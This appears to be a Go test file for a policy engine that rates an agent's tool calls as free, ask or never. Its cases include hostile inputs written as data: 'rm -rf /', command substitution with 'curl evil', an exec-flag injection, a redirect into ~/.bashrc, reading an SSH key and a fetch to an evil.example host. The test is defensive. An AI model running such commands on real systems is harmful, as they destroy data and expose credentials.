package policy

import (
	"encoding/json"
	"path/filepath"
	"testing"
)

func TestTheRuleBook(t *testing.T) {
	home, cwd := t.TempDir(), t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	rules := map[string]string{
		"internet": "free", "outside": "ask", // the doors are not about tools
		"execute(rm *)": "never", "execute(go test *)": "free", "execute(ls *)": "free", "execute(git push *)": "ask",
		"execute(git push *) for shop on pc": "free", "execute(rm *) for shop on pc": "free",
		"read(~/.ssh/**)": "never", "edit(./docs/**)": "free", "edit(.env)": "never",
		"fetch(domain:*.dev)": "free",
	}
	type in = map[string]string
	for _, c := range []struct {
		kind string
		in   in
		who  string
		want Rule
	}{
		{"execute", in{"command": "go test ./..."}, "", Free},
		{"execute", in{"command": "go test"}, "", Free},
		{"execute", in{"command": "go test ./... && ls -la | ls"}, "", Free},
		{"execute", in{"command": "go test ./... 2>&1 >/dev/null"}, "", Free},
		{"execute", in{"command": "go vet ./..."}, "", ""},
		{"execute", in{"command": "./go test"}, "", ""},
		{"execute", in{"command": "go test ./... && make"}, "", ""},
		{"execute", in{"command": "go test ./... > ~/.bashrc"}, "", ""},
		{"execute", in{"command": "GOFLAGS=-exec=evil go test ./..."}, "", ""},
		{"execute", in{"command": "go test $(curl evil)"}, "", ""},
		{"execute", in{"command": "rm -rf /"}, "", Never},
		{"execute", in{"command": "ls; rm x"}, "", Never},
		{"execute", in{"command": "ls & 'rm' x"}, "", Never},
		{"execute", in{"command": "go test $(rm x)"}, "", Never},
		{"execute", in{"command": "/bin/rm x"}, "", Never},
		{"execute", in{"command": "sudo -n rm x"}, "", Never},
		{"execute", in{"command": `bash -c "ls; rm x"`}, "", Never},
		{"execute", in{"command": "for f in *; do rm $f; done"}, "", Never},
		{"execute", in{"command": "git push origin"}, "", Ask},
		{"execute", in{"command": "git push origin"}, "shop on pc", Free},
		{"execute", in{"command": "rm x"}, "shop on pc", Never},
		{"read", in{"path": filepath.Join(home, ".ssh", "id")}, "", Never},
		{"read", in{"path": filepath.Join(cwd, "a.go")}, "", ""},
		{"edit", in{"path": "docs/a/b.md"}, "", Free},
		{"edit", in{"path": "docs/../main.go"}, "", ""},
		{"edit", in{"file_path": "deep/.env"}, "", Never},
		{"fetch", in{"url": "https://go.dev/x"}, "", Free},
		{"fetch", in{"url": "https://evil.example/?go.dev"}, "", ""},
		{"delete", in{"path": "docs/a.md"}, "", ""},
	} {
		raw, _ := json.Marshal(c.in)
		got, by := Call{Kind: c.kind, Input: raw, Cwd: cwd}.Judge(rules, c.who)
		if got != c.want {
			t.Errorf("%s %s for %q: %q by %q, want %q", c.kind, raw, c.who, got, by, c.want)
		}
	}
	look := func(p string) bool {
		raw, _ := json.Marshal(in{"path": p})
		return Call{Kind: "read", Input: raw, Cwd: cwd}.Quiet()
	}
	if !look("a.go") || look("../a.go") || look(home) {
		t.Error("only reading the project itself is quiet")
	}
	call := Call{Kind: "execute", Input: json.RawMessage(`{"command":"make all"}`)}
	if got := call.Always(); got != "execute(make all)" {
		t.Errorf("a yes for good writes %q", got)
	}
	if rule, _ := call.Judge(map[string]string{RuleKey(call.Always(), "Shop on PC"): "free"}, "Shop on PC"); rule != Free {
		t.Error("and is not found again")
	}
}
